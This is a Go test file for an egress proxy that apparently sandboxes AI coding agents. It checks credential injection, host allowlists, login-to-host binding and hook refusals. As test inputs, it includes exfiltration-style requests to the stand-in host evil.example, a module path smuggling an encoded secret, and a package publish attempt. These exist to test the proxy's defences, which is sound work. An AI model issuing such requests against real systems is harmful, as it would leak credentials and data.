package egress

import (
	"bufio"
	"context"
	"crypto/tls"
	"crypto/x509"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/silver2dream/ai-workflow-kit/internal/guard"
)

// memRecorder keeps what the proxy says, and lets a test wait for it.
type memRecorder struct {
	mu       sync.Mutex
	conns    []Connection
	verdicts []guard.Verdict
	got      chan struct{}
}

func newMemRecorder() *memRecorder { return &memRecorder{got: make(chan struct{}, 256)} }

func (m *memRecorder) Connection(_ Dispatch, c Connection) {
	m.mu.Lock()
	m.conns = append(m.conns, c)
	m.mu.Unlock()
	m.got <- struct{}{}
}

func (m *memRecorder) Verdict(_ Dispatch, v guard.Verdict) {
	m.mu.Lock()
	m.verdicts = append(m.verdicts, v)
	m.mu.Unlock()
}

// wait waits for n more connections to end and returns every one so far.
func (m *memRecorder) wait(t *testing.T, n int) []Connection {
	t.Helper()
	for i := 0; i < n; i++ {
		select {
		case <-m.got:
		case <-time.After(10 * time.Second):
			t.Fatalf("waited for %d connection event(s), got %d", n, i)
		}
	}
	m.mu.Lock()
	defer m.mu.Unlock()
	return append([]Connection(nil), m.conns...)
}

// waitRequests waits until the connections that ended carried n requests in
// all: a client may spread its requests over connections as it likes.
func (m *memRecorder) waitRequests(t *testing.T, n int) []Connection {
	t.Helper()
	deadline := time.After(10 * time.Second)
	for {
		m.mu.Lock()
		total := 0
		for _, c := range m.conns {
			total += c.Requests
		}
		conns := append([]Connection(nil), m.conns...)
		m.mu.Unlock()
		if total >= n {
			return conns
		}
		select {
		case <-m.got:
		case <-deadline:
			t.Fatalf("waited for %d requests in the connection events, got %d", n, total)
		}
	}
}

func (m *memRecorder) verdictsSoFar() []guard.Verdict {
	m.mu.Lock()
	defer m.mu.Unlock()
	return append([]guard.Verdict(nil), m.verdicts...)
}

// seenRequest is what reached the upstream.
type seenRequest struct {
	Method, Path, Query, Host string
	Header                    http.Header
	Body                      string
}

// upstream stands for every host: the proxy's transport dials it whatever
// the host.
type upstream struct {
	srv  *httptest.Server
	mu   sync.Mutex
	seen []seenRequest
}

func newUpstream(t *testing.T, handle http.HandlerFunc) *upstream {
	u := &upstream{}
	u.srv = httptest.NewUnstartedServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		body, _ := io.ReadAll(r.Body)
		u.mu.Lock()
		u.seen = append(u.seen, seenRequest{Method: r.Method, Path: r.URL.Path, Query: r.URL.RawQuery, Host: r.Host, Header: r.Header.Clone(), Body: string(body)})
		u.mu.Unlock()
		if handle != nil {
			handle(w, r)
			return
		}
		io.WriteString(w, "answered "+r.URL.Path)
	}))
	u.srv.EnableHTTP2 = true
	u.srv.StartTLS()
	t.Cleanup(u.srv.Close)
	return u
}

func (u *upstream) requests() []seenRequest {
	u.mu.Lock()
	defer u.mu.Unlock()
	return append([]seenRequest(nil), u.seen...)
}

func (u *upstream) transport() *http.Transport {
	pool := x509.NewCertPool()
	pool.AddCert(u.srv.Certificate())
	addr := u.srv.Listener.Addr().String()
	return &http.Transport{
		DialContext: func(ctx context.Context, network, _ string) (net.Conn, error) {
			return (&net.Dialer{}).DialContext(ctx, network, addr)
		},
		TLSClientConfig:   &tls.Config{RootCAs: pool, ServerName: "example.com"},
		ForceAttemptHTTP2: true,
	}
}

type harness struct {
	session  *Session
	recorder *memRecorder
	ca       *CA
	up       *upstream
}

func start(t *testing.T, policy Policy, logins Logins, handle http.HandlerFunc) *harness {
	t.Helper()
	ca, err := LoadCA(t.TempDir(), nil)
	if err != nil {
		t.Fatal(err)
	}
	up := newUpstream(t, handle)
	rec := newMemRecorder()
	transport := up.transport()
	t.Cleanup(transport.CloseIdleConnections)
	p := &Proxy{CA: ca, Logins: logins, Upstream: transport, Recorder: rec}
	s, err := p.Open("127.0.0.1:0", nil, policy, Dispatch{Issue: 7})
	if err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { s.Close() })
	return &harness{session: s, recorder: rec, ca: ca, up: up}
}

// client is a container's client: it goes through the proxy and trusts its
// authority only.
func (h *harness) client(t *testing.T) *http.Client {
	pool := x509.NewCertPool()
	pool.AddCert(h.ca.Certificate())
	proxyURL, _ := url.Parse("http://" + h.session.Addr().String())
	tr := &http.Transport{Proxy: http.ProxyURL(proxyURL), TLSClientConfig: &tls.Config{RootCAs: pool}}
	t.Cleanup(tr.CloseIdleConnections)
	return &http.Client{Transport: tr, Timeout: 10 * time.Second}
}

func done(c *http.Client) { c.Transport.(*http.Transport).CloseIdleConnections() }

func implementerPolicy() Policy {
	return PolicyFor(Spec{Role: "implementer", Backend: "claude-code", Toolchains: []string{"go", "node"}})
}

var subscription = StaticLogins{LoginAnthropic: {Kind: KindToken, Token: "real-claude-token"}}

func TestProxy_PutsInTheRealLogin(t *testing.T) {
	h := start(t, implementerPolicy(), subscription, nil)
	c := h.client(t)
	req, _ := http.NewRequest("POST", "https://api.anthropic.com/v1/messages?beta=true", strings.NewReader(`{"model":"m"}`))
	req.Header.Set("Authorization", "Bearer awkit-placeholder")
	req.Header.Set("X-Api-Key", "from-the-container")
	req.Header.Set("Cookie", "session=attacker")
	req.Header.Set("Anthropic-Beta", "claude-code-20250219,"+oauthBeta)
	resp, err := c.Do(req)
	if err != nil {
		t.Fatal(err)
	}
	body, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	if resp.StatusCode != 200 || string(body) != "answered /v1/messages" {
		t.Fatalf("status %d, body %q", resp.StatusCode, body)
	}
	got := h.up.requests()
	if len(got) != 1 {
		t.Fatalf("the upstream got %d requests", len(got))
	}
	r := got[0]
	if r.Header.Get("Authorization") != "Bearer real-claude-token" || r.Header.Get("X-Api-Key") != "" || r.Header.Get("Cookie") != "" {
		t.Fatalf("the upstream got the wrong login: %v", r.Header)
	}
	if r.Header.Get("Anthropic-Beta") != "claude-code-20250219,"+oauthBeta {
		t.Fatalf("anthropic-beta = %q", r.Header.Get("Anthropic-Beta"))
	}
	if r.Host != "api.anthropic.com" || r.Query != "beta=true" || r.Body != `{"model":"m"}` || r.Method != "POST" {
		t.Fatalf("the request changed on its way: %+v", r)
	}
	for _, name := range []string{"X-Forwarded-For", "Forwarded", "Proxy-Authorization", "Via"} {
		if r.Header.Get(name) != "" {
			t.Fatalf("the upstream got %s: %q", name, r.Header.Get(name))
		}
	}
	done(c)
	conns := h.recorder.wait(t, 1)
	ev := conns[0]
	if !ev.Allowed || ev.Host != "api.anthropic.com" || ev.Role != "implementer" || ev.Requests != 1 || ev.Up == 0 || ev.Down == 0 || ev.Reason != "" || len(ev.Refused) != 0 {
		t.Fatalf("event = %+v", ev)
	}
	if ev.Login != LoginAnthropic || ev.LoginPut != 1 {
		t.Fatalf("the event does not say the login was put in: %+v", ev)
	}
	if v := h.recorder.verdictsSoFar(); len(v) != 0 {
		t.Fatalf("an allowed request made verdicts: %+v", v)
	}
}

func TestProxy_RefusesAHostTheRoleMayNotReach(t *testing.T) {
	h := start(t, implementerPolicy(), subscription, nil)
	c := h.client(t)
	for i := 0; i < 2; i++ {
		if _, err := c.Get("https://evil.example/upload?data=secret"); err == nil {
			t.Fatal("a host off the list was reached")
		}
	}
	conns := h.recorder.wait(t, 2)
	for _, ev := range conns {
		if ev.Allowed || ev.Host != "evil.example" || ev.Rule != RuleVersion+"#host" || !strings.Contains(ev.Reason, "api.anthropic.com") {
			t.Fatalf("event = %+v", ev)
		}
	}
	verdicts := h.recorder.verdictsSoFar()
	if len(verdicts) != 1 {
		t.Fatalf("%d verdicts for the same attempt; want one", len(verdicts))
	}
	v := verdicts[0]
	if v.Result != guard.Block || v.Class != guard.Security || v.Stage != guard.StageTool || v.Rule != RuleVersion+"#host" || v.Source != "implementer → evil.example" {
		t.Fatalf("verdict = %+v", v)
	}
	if len(h.up.requests()) != 0 {
		t.Fatal("the upstream was reached")
	}
}

// A login goes to its own host only, whatever a rule says: the proxy checks
// it where it puts the login in (what CVE-2026-136998 in Docker Sandboxes
// did not).
func TestProxy_ALoginGoesToItsHostOnly(t *testing.T) {
	policy := Policy{Role: "implementer", Rules: []Rule{
		{Host: "evil.example", Methods: []string{"POST"}, Login: LoginAnthropic},
		{Host: "api.openai.com", Methods: []string{"POST"}, Login: LoginChatGPT},
	}}
	logins := StaticLogins{LoginAnthropic: {Kind: KindToken, Token: "real-claude-token"}, LoginChatGPT: {Kind: KindToken, Token: "real-chatgpt", Account: "a"}}
	h := start(t, policy, logins, nil)
	c := h.client(t)
	for _, url := range []string{"https://evil.example/v1/messages", "https://api.openai.com/v1/responses"} {
		resp, err := c.Post(url, "application/json", strings.NewReader("{}"))
		if err != nil {
			t.Fatal(err)
		}
		body, _ := io.ReadAll(resp.Body)
		resp.Body.Close()
		if resp.StatusCode != http.StatusForbidden || !strings.Contains(string(body), "#login-host") {
			t.Fatalf("%s: status %d, %q", url, resp.StatusCode, body)
		}
	}
	if got := h.up.requests(); len(got) != 0 {
		t.Fatalf("a login went to another host: %+v", got)
	}
	done(c)
	for _, ev := range h.recorder.waitRequests(t, 2) {
		if ev.Login != "" || ev.LoginPut != 0 {
			t.Fatalf("the event says a login was put in: %+v", ev)
		}
	}
	verdicts := h.recorder.verdictsSoFar()
	if len(verdicts) != 2 || verdicts[0].Rule != RuleVersion+"#login-host" {
		t.Fatalf("verdicts = %+v", verdicts)
	}
}

// Every policy awkit makes names each login on its own host only.
func TestPolicyFor_LoginsOnTheirHosts(t *testing.T) {
	for _, role := range []string{"implementer", "reviewer", "resolver", "triage", RoleVerify} {
		for _, backend := range []string{"claude-code", "codex", ""} {
			for _, login := range []string{LoginChatGPT, LoginOpenAI} {
				p := PolicyFor(Spec{Role: role, Backend: backend, CodexLogin: login, Toolchains: []string{"go", "node", "python", "dotnet"},
					Sources: []string{"api.anthropic.com", "chatgpt.com", "api.openai.com", "npm.example.com"}})
				for _, r := range p.Rules {
					if r.Login != "" && loginHosts[r.Login] != r.Host {
						t.Fatalf("%s/%s: the %s login is named on %s", role, backend, r.Login, r.Host)
					}
				}
			}
		}
	}
}

// A container's hook asks the session; the answer is the session's hook's,
// and no connection is recorded for it.
func TestSession_AnswersTheHook(t *testing.T) {
	h := start(t, implementerPolicy(), subscription, nil)
	ask := func(body string) (int, map[string]any) {
		t.Helper()
		conn, err := net.Dial("tcp", h.session.Addr().String())
		if err != nil {
			t.Fatal(err)
		}
		defer conn.Close()
		fmt.Fprintf(conn, "POST %s HTTP/1.1\r\nHost: egress:3128\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n%s", HookPath, len(body), body)
		resp, err := http.ReadResponse(bufio.NewReader(conn), nil)
		if err != nil {
			t.Fatal(err)
		}
		defer resp.Body.Close()
		var answer map[string]any
		json.NewDecoder(resp.Body).Decode(&answer)
		return resp.StatusCode, answer
	}
	if code, a := ask(`{"tool_name":"Read"}`); code != 200 || a["allow"] != false || !strings.Contains(a["reason"].(string), "no check") {
		t.Fatalf("no hook: %d %v", code, a)
	}
	var given []string
	h.session.SetHook(func(input []byte) (bool, string) {
		given = append(given, string(input))
		if strings.Contains(string(input), "push") {
			return false, "pushing is the engine's"
		}
		return true, ""
	})
	if _, a := ask(`{"tool_name":"Read"}`); a["allow"] != true {
		t.Fatalf("an allowed call: %v", a)
	}
	if _, a := ask(`{"tool_name":"Bash","tool_input":{"command":"git push"}}`); a["allow"] != false || a["reason"] != "pushing is the engine's" {
		t.Fatalf("a refused call: %v", a)
	}
	if len(given) != 2 || given[0] != `{"tool_name":"Read"}` {
		t.Fatalf("the hook was given %q", given)
	}
	// A request to another host through the proxy is not the hook, though
	// its path is the hook's: only one asked of the proxy itself is.
	conn, err := net.Dial("tcp", h.session.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	body := `{"tool_name":"Read"}`
	fmt.Fprintf(conn, "POST http://example.com%s HTTP/1.1\r\nHost: example.com\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n%s", HookPath, len(body), body)
	resp, err := http.ReadResponse(bufio.NewReader(conn), nil)
	if err != nil {
		t.Fatal(err)
	}
	answer, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	conn.Close()
	if resp.StatusCode == 200 || strings.Contains(string(answer), `"allow"`) || len(given) != 2 {
		t.Fatalf("a proxied request to the hook's path was answered as the hook: %d %s", resp.StatusCode, answer)
	}
	h.recorder.wait(t, 1)
	h.recorder.mu.Lock()
	h.recorder.conns = nil
	h.recorder.verdicts = nil
	h.recorder.mu.Unlock()
	c := h.client(t)
	resp, err = c.Get("https://registry.npmjs.org/lodash")
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	done(c)
	h.recorder.wait(t, 1)
	time.Sleep(100 * time.Millisecond)
	h.recorder.mu.Lock()
	defer h.recorder.mu.Unlock()
	if len(h.recorder.conns) != 1 || h.recorder.conns[0].Host != "registry.npmjs.org" {
		t.Fatalf("the hook's requests were recorded as connections: %+v", h.recorder.conns)
	}
	if len(h.recorder.verdicts) != 0 {
		t.Fatalf("the hook's requests made verdicts of the proxy's: %+v", h.recorder.verdicts)
	}
}

// A connection that sends nothing (the relay's check) is not recorded.
func TestProxy_AConnectionThatSaysNothing(t *testing.T) {
	h := start(t, implementerPolicy(), subscription, nil)
	conn, err := net.Dial("tcp", h.session.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	conn.Close()
	c := h.client(t)
	resp, err := c.Get("https://registry.npmjs.org/lodash")
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	done(c)
	h.recorder.wait(t, 1)
	time.Sleep(100 * time.Millisecond)
	h.recorder.mu.Lock()
	defer h.recorder.mu.Unlock()
	if len(h.recorder.conns) != 1 || h.recorder.conns[0].Host != "registry.npmjs.org" {
		t.Fatalf("events = %+v", h.recorder.conns)
	}
}

// A host the CLI reaches on its own is refused with no verdict.
func TestProxy_BackgroundHost(t *testing.T) {
	h := start(t, PolicyFor(Spec{Role: "implementer", Backend: "codex"}), nil, nil)
	c := h.client(t)
	if _, err := c.Get("https://ab.chatgpt.com/v1/initialize"); err == nil {
		t.Fatal("a background host was reached")
	}
	ev := h.recorder.wait(t, 1)[0]
	if ev.Allowed || !ev.Background || ev.Rule != RuleVersion+"#host" || !strings.Contains(ev.Reason, "on its own") {
		t.Fatalf("event = %+v", ev)
	}
	if v := h.recorder.verdictsSoFar(); len(v) != 0 {
		t.Fatalf("verdicts = %+v", v)
	}
}

// What the host answered is counted, so a host that refuses the login is
// seen in the events.
func TestProxy_CountsTheAnswers(t *testing.T) {
	h := start(t, implementerPolicy(), subscription, func(w http.ResponseWriter, r *http.Request) {
		if strings.HasSuffix(r.URL.Path, "/denied") {
			w.WriteHeader(http.StatusUnauthorized)
			return
		}
		io.WriteString(w, "ok")
	})
	tc := h.tunnel(t, "registry.npmjs.org")
	br := bufio.NewReader(tc)
	for _, path := range []string{"/a", "/b", "/denied"} {
		fmt.Fprintf(tc, "GET %s HTTP/1.1\r\nHost: registry.npmjs.org\r\n\r\n", path)
		resp, err := http.ReadResponse(br, nil)
		if err != nil {
			t.Fatal(err)
		}
		io.Copy(io.Discard, resp.Body)
		resp.Body.Close()
	}
	tc.Close()
	ev := h.recorder.wait(t, 1)[0]
	if ev.Statuses[200] != 2 || ev.Statuses[401] != 1 || len(ev.Statuses) != 2 {
		t.Fatalf("statuses = %v", ev.Statuses)
	}
}

func TestProxy_RefusedConnections(t *testing.T) {
	h := start(t, implementerPolicy(), subscription, nil)
	cases := []struct {
		name, send, rule string
	}{
		{"another port", "CONNECT api.anthropic.com:8443 HTTP/1.1\r\nHost: api.anthropic.com:8443\r\n\r\n", "#port"},
		{"plain HTTP", "GET http://registry.npmjs.org/lodash HTTP/1.1\r\nHost: registry.npmjs.org\r\n\r\n", "#scheme"},
		{"a host with a trailing dot, off the list", "CONNECT evil.example.:443 HTTP/1.1\r\nHost: evil.example.:443\r\n\r\n", "#host"},
	}
	for i, c := range cases {
		conn, err := net.Dial("tcp", h.session.Addr().String())
		if err != nil {
			t.Fatal(err)
		}
		io.WriteString(conn, c.send)
		resp, err := http.ReadResponse(bufio.NewReader(conn), &http.Request{Method: "CONNECT"})
		if err != nil {
			t.Fatalf("%s: %v", c.name, err)
		}
		body, _ := io.ReadAll(resp.Body)
		conn.Close()
		if resp.StatusCode != http.StatusForbidden || !strings.Contains(string(body), "network policy") {
			t.Fatalf("%s: status %d, body %q", c.name, resp.StatusCode, body)
		}
		ev := h.recorder.wait(t, 1)[i]
		if ev.Allowed || ev.Rule != RuleVersion+c.rule {
			t.Fatalf("%s: event %+v", c.name, ev)
		}
	}
	if len(h.recorder.verdictsSoFar()) != len(cases) {
		t.Fatalf("verdicts = %+v", h.recorder.verdictsSoFar())
	}
	conn, _ := net.Dial("tcp", h.session.Addr().String())
	io.WriteString(conn, "\x16\x03\x01 not http\r\n\r\n")
	conn.Close()
	if ev := h.recorder.wait(t, 1)[len(cases)]; ev.Allowed || ev.Reason == "" {
		t.Fatalf("a connection that is no request: %+v", ev)
	}
}

func TestProxy_RefusesInsideAnAllowedTunnel(t *testing.T) {
	h := start(t, PolicyFor(Spec{Role: "implementer", Backend: "codex", Toolchains: []string{"go", "node"}}), StaticLogins{LoginChatGPT: {Kind: KindToken, Token: "t", Account: "a"}}, nil)
	c := h.client(t)
	cases := []struct {
		method, url string
		status      int
		rule        string
		background  bool
	}{
		{"PUT", "https://registry.npmjs.org/evil-package", 403, "#method", false},
		{"GET", "https://registry.npmjs.org/lodash", 200, "", false},
		{"GET", "https://proxy.golang.org/evil.example/c2VjcmV0/@v/list", 403, "#module", false},
		{"GET", "https://proxy.golang.org/github.com/stretchr/testify/@v/list", 200, "", false},
		{"GET", "https://chatgpt.com/backend-api/ps/plugins/installed", 403, "#path", true},
		{"GET", "https://chatgpt.com/backend-api/conversation", 403, "#path", false},
	}
	for _, tc := range cases {
		req, _ := http.NewRequest(tc.method, tc.url, nil)
		req.Header.Set("Authorization", "Bearer container-npm-token")
		resp, err := c.Do(req)
		if err != nil {
			t.Fatalf("%s %s: %v", tc.method, tc.url, err)
		}
		body, _ := io.ReadAll(resp.Body)
		resp.Body.Close()
		if resp.StatusCode != tc.status {
			t.Fatalf("%s %s: status %d (%s)", tc.method, tc.url, resp.StatusCode, body)
		}
		if tc.status == 403 && !strings.Contains(string(body), RuleVersion+tc.rule) {
			t.Fatalf("%s %s: the answer does not say the rule: %q", tc.method, tc.url, body)
		}
	}
	for _, r := range h.up.requests() {
		if r.Method != "GET" || r.Header.Get("Authorization") != "" {
			t.Fatalf("the upstream got %s %s with Authorization %q", r.Method, r.Path, r.Header.Get("Authorization"))
		}
	}
	if len(h.up.requests()) != 2 {
		t.Fatalf("the upstream got %d requests, want the 2 allowed", len(h.up.requests()))
	}
	done(c)
	conns := h.recorder.waitRequests(t, len(cases))
	refused := map[string]Refusal{}
	for _, ev := range conns {
		if !ev.Allowed {
			t.Fatalf("a tunnel was refused: %+v", ev)
		}
		for _, r := range ev.Refused {
			refused[r.Method+" "+r.Path] = r
		}
	}
	if r := refused["GET /backend-api/ps/plugins/installed"]; !r.Background {
		t.Fatalf("the plugins request is not background: %+v", r)
	}
	verdicts := h.recorder.verdictsSoFar()
	if len(verdicts) != 3 {
		t.Fatalf("verdicts = %+v; want the method, the module and the page, not the background", verdicts)
	}
}

// A request inside a tunnel must be for the tunnel's host.
func TestProxy_RefusesAnotherHostInsideATunnel(t *testing.T) {
	h := start(t, implementerPolicy(), subscription, nil)
	tc := h.tunnel(t, "api.anthropic.com")
	io.WriteString(tc, "POST /v1/messages HTTP/1.1\r\nHost: evil.example\r\nContent-Length: 0\r\n\r\n")
	resp, err := http.ReadResponse(bufio.NewReader(tc), nil)
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	tc.Close()
	if resp.StatusCode != 403 || len(h.up.requests()) != 0 {
		t.Fatalf("status %d, upstream got %d", resp.StatusCode, len(h.up.requests()))
	}
	ev := h.recorder.wait(t, 1)[0]
	if len(ev.Refused) != 1 || ev.Refused[0].Rule != RuleVersion+"#host" {
		t.Fatalf("event = %+v", ev)
	}
}

// tunnel opens a tunnel through the proxy by hand and starts its TLS.
func (h *harness) tunnel(t *testing.T, host string) *tls.Conn {
	t.Helper()
	conn, err := net.Dial("tcp", h.session.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	fmt.Fprintf(conn, "CONNECT %s:443 HTTP/1.1\r\nHost: %s:443\r\n\r\n", host, host)
	br := bufio.NewReader(conn)
	resp, err := http.ReadResponse(br, &http.Request{Method: "CONNECT"})
	if err != nil || resp.StatusCode != 200 {
		t.Fatalf("CONNECT %s: %v %v", host, resp, err)
	}
	pool := x509.NewCertPool()
	pool.AddCert(h.ca.Certificate())
	tc := tls.Client(conn, &tls.Config{RootCAs: pool, ServerName: host})
	if err := tc.Handshake(); err != nil {
		t.Fatal(err)
	}
	t.Cleanup(func() { tc.Close() })
	return tc
}

func TestProxy_WebSocket(t *testing.T) {
	h := start(t, PolicyFor(Spec{Role: "implementer", Backend: "codex"}), StaticLogins{LoginChatGPT: {Kind: KindToken, Token: "real-access", Account: "real-account"}}, func(w http.ResponseWriter, r *http.Request) {
		if !upgrade(r) {
			http.Error(w, "want a websocket", 400)
			return
		}
		conn, brw, err := w.(http.Hijacker).Hijack()
		if err != nil {
			return
		}
		defer conn.Close()
		brw.WriteString("HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\n\r\n")
		brw.Flush()
		line, _ := brw.ReadString('\n')
		brw.WriteString("echo " + line)
		brw.Flush()
	})
	tc := h.tunnel(t, "chatgpt.com")
	io.WriteString(tc, "GET /backend-api/codex/responses HTTP/1.1\r\nHost: chatgpt.com\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Version: 13\r\nSec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\nAuthorization: Bearer fake-jwt\r\nChatGPT-Account-Id: awkit-placeholder\r\n\r\n")
	br := bufio.NewReader(tc)
	resp, err := http.ReadResponse(br, &http.Request{Method: "GET"})
	if err != nil {
		t.Fatal(err)
	}
	if resp.StatusCode != http.StatusSwitchingProtocols {
		body, _ := io.ReadAll(resp.Body)
		t.Fatalf("status %d: %s", resp.StatusCode, body)
	}
	io.WriteString(tc, "hello\n")
	tc.SetReadDeadline(time.Now().Add(5 * time.Second))
	line, err := br.ReadString('\n')
	if err != nil || line != "echo hello\n" {
		t.Fatalf("read %q, %v", line, err)
	}
	r := h.up.requests()[0]
	if r.Header.Get("Authorization") != "Bearer real-access" || r.Header.Get("Chatgpt-Account-Id") != "real-account" {
		t.Fatalf("the upgrade carried %v", r.Header)
	}
	tc.Close()
	if ev := h.recorder.wait(t, 1)[0]; !ev.Allowed || ev.Requests != 1 {
		t.Fatalf("event = %+v", ev)
	}
}

// A streamed answer reaches the container as it comes, not when it ends.
func TestProxy_Streams(t *testing.T) {
	release := make(chan struct{})
	h := start(t, implementerPolicy(), subscription, func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "text/event-stream")
		w.WriteHeader(200)
		io.WriteString(w, "data: one\n\n")
		w.(http.Flusher).Flush()
		<-release
		io.WriteString(w, "data: two\n\n")
	})
	c := h.client(t)
	resp, err := c.Post("https://api.anthropic.com/v1/messages", "application/json", strings.NewReader("{}"))
	if err != nil {
		close(release)
		t.Fatal(err)
	}
	defer resp.Body.Close()
	first := make(chan string, 1)
	go func() {
		line, _ := bufio.NewReader(resp.Body).ReadString('\n')
		first <- line
	}()
	select {
	case line := <-first:
		if line != "data: one\n" {
			t.Fatalf("first line %q", line)
		}
	case <-time.After(5 * time.Second):
		close(release)
		t.Fatal("the first event did not come before the answer ended")
	}
	close(release)
}

func TestProxy_NoLogin(t *testing.T) {
	h := start(t, implementerPolicy(), nil, nil)
	c := h.client(t)
	resp, err := c.Post("https://api.anthropic.com/v1/messages", "application/json", strings.NewReader("{}"))
	if err != nil {
		t.Fatal(err)
	}
	body, _ := io.ReadAll(resp.Body)
	resp.Body.Close()
	if resp.StatusCode != http.StatusUnauthorized || !strings.Contains(string(body), "sign in to the backend's CLI") {
		t.Fatalf("status %d, body %q", resp.StatusCode, body)
	}
	if len(h.up.requests()) != 0 {
		t.Fatal("a request with no login reached the upstream")
	}
	done(c)
	ev := h.recorder.wait(t, 1)[0]
	if len(ev.Refused) != 1 || ev.Refused[0].Rule != RuleVersion+"#login" || !ev.Refused[0].Background {
		t.Fatalf("event = %+v", ev)
	}
	if len(h.recorder.verdictsSoFar()) != 0 {
		t.Fatal("a missing login is not the agent's doing, but it made a verdict")
	}
}

func TestProxy_AContainerThatDoesNotTrustTheAuthority(t *testing.T) {
	h := start(t, implementerPolicy(), subscription, nil)
	proxyURL, _ := url.Parse("http://" + h.session.Addr().String())
	c := &http.Client{Transport: &http.Transport{Proxy: http.ProxyURL(proxyURL)}, Timeout: 10 * time.Second}
	if _, err := c.Get("https://registry.npmjs.org/lodash"); err == nil {
		t.Fatal("a client that does not trust the authority got through")
	}
	ev := h.recorder.wait(t, 1)[0]
	if !ev.Allowed || !strings.Contains(ev.Reason, "did not take the proxy's certificate") {
		t.Fatalf("event = %+v", ev)
	}
}

func TestProxy_UpstreamUnreachable(t *testing.T) {
	h := start(t, implementerPolicy(), subscription, nil)
	h.up.srv.Close()
	c := h.client(t)
	resp, err := c.Get("https://registry.npmjs.org/lodash")
	if err != nil {
		t.Fatal(err)
	}
	resp.Body.Close()
	if resp.StatusCode != http.StatusBadGateway {
		t.Fatalf("status %d", resp.StatusCode)
	}
	done(c)
	if ev := h.recorder.wait(t, 1)[0]; !strings.Contains(ev.Reason, "could not be reached") {
		t.Fatalf("event = %+v", ev)
	}
}

// One tunnel carries many requests, and makes one event.
func TestProxy_OneEventForATunnel(t *testing.T) {
	h := start(t, implementerPolicy(), subscription, nil)
	tc := h.tunnel(t, "registry.npmjs.org")
	br := bufio.NewReader(tc)
	for i := 0; i < 3; i++ {
		fmt.Fprintf(tc, "GET /pkg%d HTTP/1.1\r\nHost: registry.npmjs.org\r\n\r\n", i)
		resp, err := http.ReadResponse(br, nil)
		if err != nil {
			t.Fatal(err)
		}
		body, _ := io.ReadAll(resp.Body)
		resp.Body.Close()
		if resp.StatusCode != 200 || string(body) != fmt.Sprintf("answered /pkg%d", i) {
			t.Fatalf("request %d: %d %q", i, resp.StatusCode, body)
		}
	}
	tc.Close()
	conns := h.recorder.wait(t, 1)
	if len(conns) != 1 || conns[0].Requests != 3 {
		t.Fatalf("events = %+v", conns)
	}
}

// Only so many refused requests are listed; the rest are counted.
func TestProxy_RefusedAreCapped(t *testing.T) {
	h := start(t, implementerPolicy(), subscription, nil)
	tc := h.tunnel(t, "registry.npmjs.org")
	br := bufio.NewReader(tc)
	for i := 0; i < maxRefused+5; i++ {
		io.WriteString(tc, "DELETE /p HTTP/1.1\r\nHost: registry.npmjs.org\r\nContent-Length: 0\r\n\r\n")
		resp, err := http.ReadResponse(br, nil)
		if err != nil {
			t.Fatal(err)
		}
		io.Copy(io.Discard, resp.Body)
		resp.Body.Close()
		if resp.StatusCode != http.StatusForbidden {
			t.Fatalf("request %d: status %d", i, resp.StatusCode)
		}
	}
	tc.Close()
	ev := h.recorder.wait(t, 1)[0]
	if len(ev.Refused) != maxRefused || ev.RefusedMore != 5 || ev.Requests != maxRefused+5 {
		t.Fatalf("refused %d, more %d, requests %d", len(ev.Refused), ev.RefusedMore, ev.Requests)
	}
	if n := len(h.recorder.verdictsSoFar()); n != 1 {
		t.Fatalf("%d verdicts for one repeated request", n)
	}
}

func TestProxy_OnlyTheRelay(t *testing.T) {
	ca, err := LoadCA(t.TempDir(), nil)
	if err != nil {
		t.Fatal(err)
	}
	rec := newMemRecorder()
	p := &Proxy{CA: ca, Recorder: rec}
	s, err := p.Open("127.0.0.1:0", func(net.Addr) bool { return false }, implementerPolicy(), Dispatch{})
	if err != nil {
		t.Fatal(err)
	}
	defer s.Close()
	conn, err := net.Dial("tcp", s.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	io.WriteString(conn, "CONNECT api.anthropic.com:443 HTTP/1.1\r\nHost: api.anthropic.com:443\r\n\r\n")
	conn.SetReadDeadline(time.Now().Add(5 * time.Second))
	if n, _ := conn.Read(make([]byte, 64)); n != 0 {
		t.Fatal("a connection from elsewhere was answered")
	}
	conn.Close()
	if ev := rec.wait(t, 1)[0]; ev.Allowed || !strings.Contains(ev.Reason, "not this dispatch's relay") {
		t.Fatalf("event = %+v", ev)
	}
}

// Closing a session ends its open tunnels and waits for their events.
func TestSession_CloseEndsTheTunnels(t *testing.T) {
	h := start(t, implementerPolicy(), subscription, nil)
	h.tunnel(t, "registry.npmjs.org")
	h.tunnel(t, "proxy.golang.org")
	closed := make(chan struct{})
	go func() {
		h.session.Close()
		close(closed)
	}()
	select {
	case <-closed:
	case <-time.After(10 * time.Second):
		t.Fatal("Close did not return with tunnels open")
	}
	if conns := h.recorder.wait(t, 2); len(conns) != 2 {
		t.Fatalf("events = %+v", conns)
	}
	if _, err := net.DialTimeout("tcp", h.session.Addr().String(), time.Second); err == nil {
		t.Fatal("a closed session still listens")
	}
	if err := h.session.Close(); err != nil {
		t.Fatalf("a second Close: %v", err)
	}
}

func TestOpen_NoAuthority(t *testing.T) {
	if _, err := (&Proxy{}).Open("127.0.0.1:0", nil, Policy{}, Dispatch{}); err == nil {
		t.Fatal("a proxy with no authority opened")
	}
}
